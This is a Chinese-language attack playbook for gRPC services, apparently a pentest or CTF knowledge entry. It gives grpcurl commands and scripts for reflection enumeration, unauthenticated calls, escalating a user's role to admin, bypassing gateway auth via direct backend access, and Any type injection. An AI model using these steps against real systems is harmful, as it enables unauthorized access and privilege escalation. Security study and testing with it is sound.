---
title: gRPC 服务面与 gRPC-Web 反射
categories: ["web"]
topics:
  - 明文 gRPC 端口与 server reflection 枚举
  - gRPC-Web 报文结构与 5 字节前缀
  - HTTP/2 伪头与 grpc-timeout
  - grpc-gateway 的 REST 映射与直连绕过
  - protobuf 未知字段与 google.protobuf.Any 类型注入
  - grpc-status-details-bin 信息泄露
signals:
  - "响应头 content-type: application/grpc"
  - "HTTP/2 上出现 grpc-status 或 te: trailers"
  - 端口 50051/9090 返回 HTTP/2 prior knowledge
  - 前端 bundle 含 grpc-web 或 application/grpc-web-text
  - grpcurl list 返回包名与方法名
  - 错误响应带 grpc-status-details-bin
load_when: 遇到 50051/9090 明文 HTTP/2 端口、响应头 `application/grpc`、前端出现 grpc-web 调用或 grpc-gateway 代理时加载；用于从反射枚举服务到直连后端绕过鉴权
---

> **适用版本**：gRPC over HTTP/2（HTTP/2 全版本）、grpc-web 协议（PROTOCOL-WEB）、grpc-gateway v1/v2、protobuf proto3
> **最后更新**：2026-12-06
> **覆盖**：端口与指纹、HTTP/2 伪头、长度前缀帧、server reflection、gRPC-Web 文本模式与 trailer 帧、grpc-gateway 绕过、Any 注入、错误详情
> **参考**：gRPC 官方 reflection 指南、grpc PROTOCOL-WEB.md、grpc PROTOCOL-HTTP2.md、protobuf proto3 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

gRPC 不是新协议，而是「HTTP/2 + 长度前缀的 protobuf」。所以**它一定跑在 HTTP/2 上**，任何 `--http2-prior-knowledge` 能连的端口都值得怀疑。

| 端口 | 典型服务 | 判断依据 |
|---|---|---|
| 50051 | gRPC 官方示例默认端口 | `content-type: application/grpc`，`grpcurl list` 有返回 |
| 9090 | grpcui / Prometheus gRPC | 页面或反射服务 |
| 8080 / 8081 | grpc-gateway（REST 转码） | 普通 HTTP/1.1 可访问，内部转发 gRPC |
| 443 / 8443 | TLS gRPC | ALPN 协商出 `h2`，`grpcurl` 不带 `-plaintext` |

首轮指纹（不要用普通 curl，默认走 HTTP/1.1 会得到 415 或空响应）：

```bash
curl -s -o /dev/null -w '%{http_code} %{content_type}\n' \
     --http2-prior-knowledge http://10.0.0.8:50051/
# 415 或 404 但带 content-type: application/grpc → 基本确认
grpcurl -plaintext 10.0.0.8:50051 list      # 有服务名 = reflection 开着
```

- 连接直接失败：可能只监听 unix socket 或要走 TLS，试 `grpcurl 10.0.0.8:50051 list`（不带 `-plaintext`）。
- `list` 报 `server does not support the reflection API`：反射关闭，转 Step 3 从前端 bundle 抠方法名。
- 415 且无 gRPC 头：是普通 HTTP/1.1 服务，不是 gRPC。

## 核心知识点

### gRPC over HTTP/2 的请求形状

一个 gRPC 调用就是一次 HTTP/2 POST：

| 元素 | 值 | 说明 |
|---|---|---|
| `:method` | `POST` | 固定 |
| `:path` | `/pkg.Service/Method` | 服务全限定名 + 方法，**这是枚举的核心目标** |
| `content-type` | `application/grpc+proto`（可省 `+proto`） | 缺失则该请求不是 gRPC |
| `te` | `trailers` | HTTP/2 要求，缺了部分实现直接 400 |
| `grpc-timeout` | `<int><H/M/S/m/u/n>`，如 `3S`、`500m` | 超时，可用于压测/绕过慢查询 |
| `grpc-encoding` | `identity` / `gzip` | 压缩算法，与帧首字节联动 |
| 响应 trailer | `grpc-status`、`grpc-message` | 状态在 **trailer** 而非 header |

message 在 body 里是**长度前缀帧**：`1 字节压缩标志 + 4 字节大端长度 + 消息体`。一个请求通常只有一帧，流式请求则多帧连续排列 —— 手工构造 payload 时必须先写这 5 字节，否则服务端按长度解析失败。

### server reflection

反射服务本身也是 gRPC 服务：`grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo`（新版为 `grpc.reflection.v1.ServerReflection`），双向流，主要请求类型：

| 请求 | 作用 |
|---|---|
| `list_services` | 列出所有服务名（不含方法） |
| `file_containing_symbol` | 给符号名（服务/方法/消息）返回其 `.proto` 的 `FileDescriptorProto` |
| `file_by_filename` | 给文件名返回 proto 描述 |

**反射默认不启用**，需要服务端显式注册（gRPC 官方文档明确写了 "Reflection is not automatically enabled"）。但 Go/Java 脚手架、Spring Boot gRPC starter、grpcui 演示工程经常默认打开，所以先试一次成本极低。

`grpcurl` 拿到 `FileDescriptorProto` 后能还原完整 `.proto` 与方法签名，等于拿到 API 文档（用法见 Step 2）。

### gRPC-Web 的不同

浏览器发不出 HTTP/2 trailer，于是有了 grpc-web：**把 trailer 塞进 body**。协议要点（PROTOCOL-WEB）：

- Content-Type 为 `application/grpc-web`、`application/grpc-web-text`，可带 `+proto|json|thrift`；缺省按 `+proto`。`grpc-web-text` 是 base64 文本流（`Accept: application/grpc-web-text` 触发），且**禁止** `Content-Transfer-Encoding: base64`。
- 帧结构不变（5 字节前缀），但响应最后一帧首字节最高位是 **`0x80`**：`10000000b`=未压缩 trailer 帧，`10000001b`=压缩 trailer 帧；内容是 HTTP/1 风格头块 `grpc-status: 0\r\n`，必须最后一条，也允许 trailers-only 响应。
- 不支持 stream-id / go-away / PING，用 EOF 关流；HTTP/1.1 头名可大小写混合，但 body 内 trailer 必须小写；客户端用 `X-User-Agent: grpc-web-javascript/0.1`。
- 实战记住：**响应不能只看 HTTP 状态码**，`grpc-status` 在 body 里，剥 5 字节头再 base64 解码。

### grpc-gateway 的 REST 映射

`grpc-gateway` 把 proto 里的 `google.api.http` 注解翻译成 REST：

```proto
service UserService {
  rpc GetUser(GetUserRequest) returns (User) { option (google.api.http) = { get: "/v1/users/{id}" }; }
}
```

问题在于：**鉴权通常只在 gateway 的 HTTP 中间件里**（JWT、API key、限流），后端 gRPC 服务自己不做校验。所以只要能从内网直连后端 50051，就能用 `grpcurl` 调 `pkg.UserService/GetUser` **绕过全部 HTTP 层鉴权**。gateway 的前缀（如 `/api/v1/`）在直连时也不存在，路径直接是 `/pkg.Service/Method`。

### protobuf 未知字段与 Any

- **未知字段保留**：proto3 解析时会保留未定义的字段号，再次序列化时原样写回。这意味着可以在不改坏消息的前提下**注入额外字段**，用于探测服务端是否把未知字段透传到下游，或污染缓存/日志。
- **`google.protobuf.Any`**：消息形如 `{"type_url": "type.googleapis.com/pkg.Msg", "value": <bytes>}`。服务端 `Any.unpack(SomeClass.class)` 会把 `value` 按 `type_url` 反序列化；JSON 侧 `@type` 字段会触发按类型名查表。
  - 攻击面：`type_url` 可控时尝试指向 classpath 上可被反序列化为「危险构造」的类型（gadget 取决于运行时有哪个库）。
  - 常见坑：`unpack` 只接受已注册到该 `TypeRegistry` 的类型，未经注册直接报 `InvalidProtocolBufferException`，**别把「报错」当「不存在」**。

### 错误详情泄露

gRPC 错误有三个层次：`grpc-status`（数字码）、`grpc-message`（percent-encoded 文本）、`grpc-status-details-bin`（base64 的 `google.rpc.Status`，其中 `details` 是 `Any` 列表）。第三方库（如 `grpc-ecosystem/go-grpc-middleware`、Java 的 `StatusProto`）经常把**异常堆栈、SQL 片段、内网地址**塞进 details。抓到后解码：

```bash
# 从 trailer 里取出 base64，直接解 google.rpc.Status（protobuf 原始格式）
grep -i 'grpc-status-details-bin' /tmp/err.txt | awk '{print $2}' | base64 -d | protoc --decode_raw
```

## 攻击链与解题流程

### Step 1 · 确认端口说的是 gRPC

**目的**：在普通 HTTP 服务里把 gRPC 挑出来，避免在 415 上空转。

**命令**：

```bash
curl -s -o /dev/null -w '%{http_code} %{content_type}\n' --http2-prior-knowledge http://10.0.0.8:50051/
curl -s --http2-prior-knowledge -H 'content-type: application/grpc' -H 'te: trailers' \
     --data-binary $'\x00\x00\x00\x00\x00' http://10.0.0.8:50051/pkg.Service/Method -v 2>&1 | tail -20
```

**失败分支**：

- `curl: (1) Unsupported protocol`：curl 未编译 HTTP/2，改用 `grpcurl` 或 `nghttp`。
- 415 且响应头无 `grpc-*`：普通 HTTP 服务。
- TLS 报错：去掉 `http://` 用 `grpcurl host:port list`（默认 TLS）。

### Step 2 · 用 reflection 枚举服务与方法

**目的**：拿到 `:path` 常量与方法签名，后续调用不需要猜。

**命令**：

```bash
grpcurl -plaintext 10.0.0.8:50051 list
grpcurl -plaintext 10.0.0.8:50051 describe pkg.UserService
grpcurl -plaintext 10.0.0.8:50051 describe pkg.UserService.GetUser
```

**失败分支**：

- `server does not support the reflection API`：反射关闭，转 Step 3。
- 返回服务名但 `describe` 失败：只注册了 v1alpha，试 `grpcurl -plaintext -import-path . list` 或换 `grpcui`。
- 只有 `grpc.health.v1.Health` / `grpc.reflection...`：业务服务在别的端口/别的 namespace，扫 50050–50100。

### Step 3 · 无反射时从前端抠方法名

**目的**：gRPC-Web 前端一定把 `:path` 硬编码在 JS 里，那是免费的方法清单。

**命令**：

```bash
# 1) 抓 bundle 里的服务路径
curl -s http://10.0.0.8:8080/static/js/main.js | grep -oE '/([a-zA-Z0-9_.]+)/[A-Za-z0-9_]+' | sort -u | head -50
# 2) 直接找 grpc-web 的特征串
curl -s http://10.0.0.8:8080/static/js/main.js | grep -oE 'application/grpc-web[^"]*' | sort -u
# 3) 有 .proto 泄露时直接编译
protoc --descriptor_set_out=/tmp/api.pb --include_imports api.proto
grpcurl -plaintext -protoset /tmp/api.pb 10.0.0.8:50051 list
```

**失败分支**：

- bundle 是 sourcemap 混淆：找 `.map` 文件，或从 `grpc-web` 的 `MethodDescriptor` 构造函数附近取字符串。
- 前端只调 gateway（REST）：回到 gateway 路径枚举，`/v1/...` 与 proto 注解一一对应。
- 什么也没有：只能盲猜 `/pkg.Service/Method`，用 `grpcurl -plaintext -d '{}' host:port /pkg.Service/Method` 看是 `Unimplemented`（服务名对）还是 `NotFound`（错）。

### Step 4 · 调方法并做越权

**目的**：验证方法是否无鉴权，以及能否横向遍历数据。

**命令**：

```bash
grpcurl -plaintext -d '{"id":1}'  10.0.0.8:50051 pkg.UserService/GetUser
grpcurl -plaintext -d '{"id":2}'  10.0.0.8:50051 pkg.UserService/GetUser
grpcurl -plaintext -d '{"user_id":1,"role":"admin"}' 10.0.0.8:50051 pkg.UserService/UpdateUser
```

**失败分支**：

- `Unauthenticated`：需要 metadata，从 gateway 或前端抓 `authorization` 头，用 `-H 'authorization: Bearer xxx'` 带上。
- `PermissionDenied`：服务端有鉴权，找 `admin` 专属方法或调 `UpdateUser` 改自己角色。
- `InvalidArgument` 但带 `grpc-status-details-bin`：按 核心知识点 解码，常泄露字段名与内部类型。

### Step 5 · gateway 直连绕过

**目的**：gateway 只保护 HTTP 入口，后端 gRPC 往往裸奔。

**命令**：

```bash
# 走 gateway（受限）
curl -s -H 'Authorization: Bearer <低权 token>' http://10.0.0.8:8080/v1/users/1
# 直连后端（绕开所有 HTTP 中间件）
grpcurl -plaintext -d '{"id":1}' 10.0.0.9:50051 pkg.UserService/GetUser
```

**失败分支**：

- 后端端口不可达：只在 127.0.0.1 或 k8s clusterIP，需要 SSRF/pivot 才能到。
- 直连报 `Unimplemented`：gateway 用了不同的服务名/版本（v2 有 `pkg.v2.UserService`）。
- 直连要求 mTLS：查是否 `-insecure` 可过，或从 gateway 容器里取证书。

### Step 6 · 错误详情与 Any 注入

**目的**：从错误里捞内部信息；有 `Any` 字段时尝试类型注入。

**命令**：

```bash
# 1) 触发错误拿 details
grpcurl -plaintext -d '{"id":"not-int"}' 10.0.0.8:50051 pkg.UserService/GetUser -v 2>&1 | tee /tmp/err.txt
grep -i 'grpc-status-details-bin' /tmp/err.txt
# 2) Any 注入：把 type_url 指到 classpath 上的可疑类型
grpcurl -plaintext -d '{"payload":{"@type":"type.googleapis.com/java.util.HashMap","x":"y"}}' \
        10.0.0.8:50051 pkg.UserService/ImportData
```

**失败分支**：

- `Unknown type`：目标 `TypeRegistry` 没注册该类型，换同一 proto 里的其他消息。
- 字段被忽略：服务端没把 `Any` 往下透传，转 Step 4 找别的 sink。
- 直接 500：可能触发了解析异常，看服务日志/响应时间差异判断是否进入危险路径。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|---|---|---|
| 反射关闭 | 未注册 reflection 服务 | 从前端 bundle 或 gateway 路由反推 `:path` |
| gRPC-Web text 模式 | 前端用 `Accept: application/grpc-web-text` | 响应是 base64 流，先解码再剥 5 字节头 |
| Envoy 前置 | 有 grpc_web / grpc_json_transcoder filter | 用普通 HTTP/1.1 就能打，`x-grpc-web` 一类头由代理识别，需实测 |
| JSON transcoding | `grpc_json_transcoder` 或 gateway `+json` | `Content-Type: application/json` 直接发，字段名用 lowerCamelCase |
| gRPC 跑在 TLS | 443/8443 | 不加 `-plaintext`；证书不校验用 `-insecure` |
| 服务端只认 gzip | `grpc-encoding: gzip` | 手工帧首字节置 1，body 用 gzip 压缩后再加 5 字节前缀 |
| 反射返回内部命名 | proto 里带 `option java_package` | 泄露内网域名、制品坐标、版本号 |
| mTLS 强制 | 后端要求客户端证书 | 从 gateway 容器/`/etc/ssl` 取证书，或改打 gateway |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| `grpcurl` | 1.9.x | 反射枚举、直调方法 |
| `grpcui` | 1.3.x | 浏览器里点着调，自动拉反射 |
| `protoc` | 3.20+ / 25.x | 编译 `.proto` 成 `-protoset` |
| `nghttp` | 1.40+ | 手写 HTTP/2 帧，调试用 |
| `curl` | ≥7.86（含 HTTP/2） | `--http2-prior-knowledge` 探活 |
| Python `grpcio` | 1.60+ | 脚本化调用与自定义 metadata |

### 脚本 1 · 反射一键枚举并导出方法清单

```bash
#!/usr/bin/env bash
# 用法: ./grpc-enum.sh 10.0.0.8:50051
TARGET="${1:?host:port}"
grpcurl -plaintext "$TARGET" list | while read -r svc; do
  # 跳过反射/健康检查自身
  case "$svc" in grpc.reflection*|grpc.health*) continue;; esac
  echo "== $svc"
  grpcurl -plaintext "$TARGET" describe "$svc" 2>/dev/null | sed -n 's/^ *rpc \([A-Za-z0-9_]*\).*/  \1/p'
done
```

### 脚本 2 · 手工构造 gRPC-Web 请求（不依赖 grpcurl）

用于只有 HTTP/1.1 的 grpc-web 端点，或需要精确控制帧的场景。

```python
#!/usr/bin/env python3
# 用法: ./gweb.py http://10.0.0.8:8080/pkg.UserService/GetUser '{"id":1}'
import base64, sys, urllib.request
url, payload = sys.argv[1], sys.argv[2].encode()
body = b'\x00' + len(payload).to_bytes(4, 'big') + payload          # 5 字节前缀
req = urllib.request.Request(url, data=base64.b64encode(body), method='POST', headers={
    'Content-Type': 'application/grpc-web-text+proto',
    'Accept': 'application/grpc-web-text', 'X-User-Agent': 'grpc-web-javascript/0.1', 'X-Grpc-Web': '1'})
dec, i = base64.b64decode(urllib.request.urlopen(req, timeout=8).read()), 0
while i < len(dec):
    flag, ln = dec[i], int.from_bytes(dec[i+1:i+5], 'big')
    print('trailer' if flag & 0x80 else 'data', ln, dec[i+5:i+5+ln][:200]); i += 5 + ln
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 用 curl 默认 HTTP/1.1 打 gRPC | 415 / 空响应 | 加 `--http2-prior-knowledge`，或直接 `grpcurl` |
| 只看 HTTP 状态码 | 200 但业务失败 | `grpc-status` 在 trailer 或 grpc-web body 尾帧 |
| 把反射关闭当端口不是 gRPC | `list` 报错就换目标 | 用空 body POST 看是否有 `application/grpc` 响应头 |
| 忘记 5 字节前缀 | 服务端 `frame too large` / 解析错 | 抓包确认首字节是压缩标志、后 4 字节是大端长度 |
| grpc-web 响应直接当 protobuf 解 | 解出乱码 | 先 base64 解码，再按 0x80 标志找 trailer 帧 |
| 认为 gateway 鉴权等于后端鉴权 | 低权 token 直连后端成功 | 从 gateway 配置里找后端 `host:port` 直连试 |
| `Any.unpack` 报错就当无洞 | `InvalidProtocolBufferException` | 换已注册类型，或看错误里是否回显 `type_url` |
| 把 `Unimplemented` 当服务不存在 | 路径猜错与服务名错混在一起 | `Unimplemented` 说明服务名对、方法名错；`NotFound`/`Unavailable` 才是服务名错 |

## 进阶方向

- **反射描述符还原**：`file_containing_symbol` 返回的 `FileDescriptorProto` 可以用 `protoc --decode` 还原出完整 `.proto`，含字段号、枚举、`google.api.http` 注解 —— 这是重新生成客户端的基础。
- **gRPC 流式方法的滥用**：双向流方法若没做消息数限制，可用大量空帧压内存；`grpc-timeout` 设为 `1n`（1 纳秒）能测出服务端是否忽略超时头。
- **`grpc-status-details-bin` 深挖**：`google.rpc.Status.details` 里的 `Any` 常带 `DebugInfo`（含堆栈）与 `BadRequest.FieldViolation`（含字段路径），部分实现还把 SQL 直接写进 `grpc-message`。
- **gRPC-Web 与 CSRF**：`application/grpc-web-text` 是 CORS 简单请求（text/plain 类），若后端无 Origin 校验，浏览器可直接跨站打 —— 但需要能构造 5 字节前缀，通常要走 `fetch` + `ArrayBuffer`。
- **与 Dubbo triple 的交叉**：Dubbo 3 的 `tri` 协议就是 gRPC 兼容协议，`grpcurl` 能直接枚举，见 `knowledge/web-zookeeper-dubbo.md`。

## 参考来源

- [gRPC 官方 · Reflection 指南（默认不启用、grpcurl 用法）](https://grpc.io/docs/guides/reflection/) （访问于 2026-12-06）
- [grpc/PROTOCOL-WEB.md（gRPC-Web 报文、trailer 帧、text 模式）](https://raw.githubusercontent.com/grpc/grpc/master/doc/PROTOCOL-WEB.md) （访问于 2026-12-06）
- [grpc/PROTOCOL-HTTP2.md（:path、te、grpc-timeout、长度前缀帧）](https://github.com/grpc/grpc/blob/master/doc/PROTOCOL-HTTP2.md) （访问于 2026-12-06）
- [grpc/grpc-proto · reflection/v1/reflection.proto](https://github.com/grpc/grpc-proto/blob/master/grpc/reflection/v1/reflection.proto) （访问于 2026-12-06）
- [fullstorydev/grpcurl（-plaintext / -protoset / describe）](https://github.com/fullstorydev/grpcurl) （访问于 2026-12-06）
- [fullstorydev/grpcui（浏览器内调用 gRPC）](https://github.com/fullstorydev/grpcui) （访问于 2026-12-06）
- [grpc-ecosystem/grpc-gateway（REST 转码与 google.api.http）](https://github.com/grpc-ecosystem/grpc-gateway) （访问于 2026-12-06）
- [Protocol Buffers · proto3 语言指南（未知字段保留、Any）](https://protobuf.dev/programming-guides/proto3/) （访问于 2026-12-06）
- [gRPC 官方 · 状态码与错误处理](https://grpc.io/docs/guides/status-codes/) （访问于 2026-12-06）
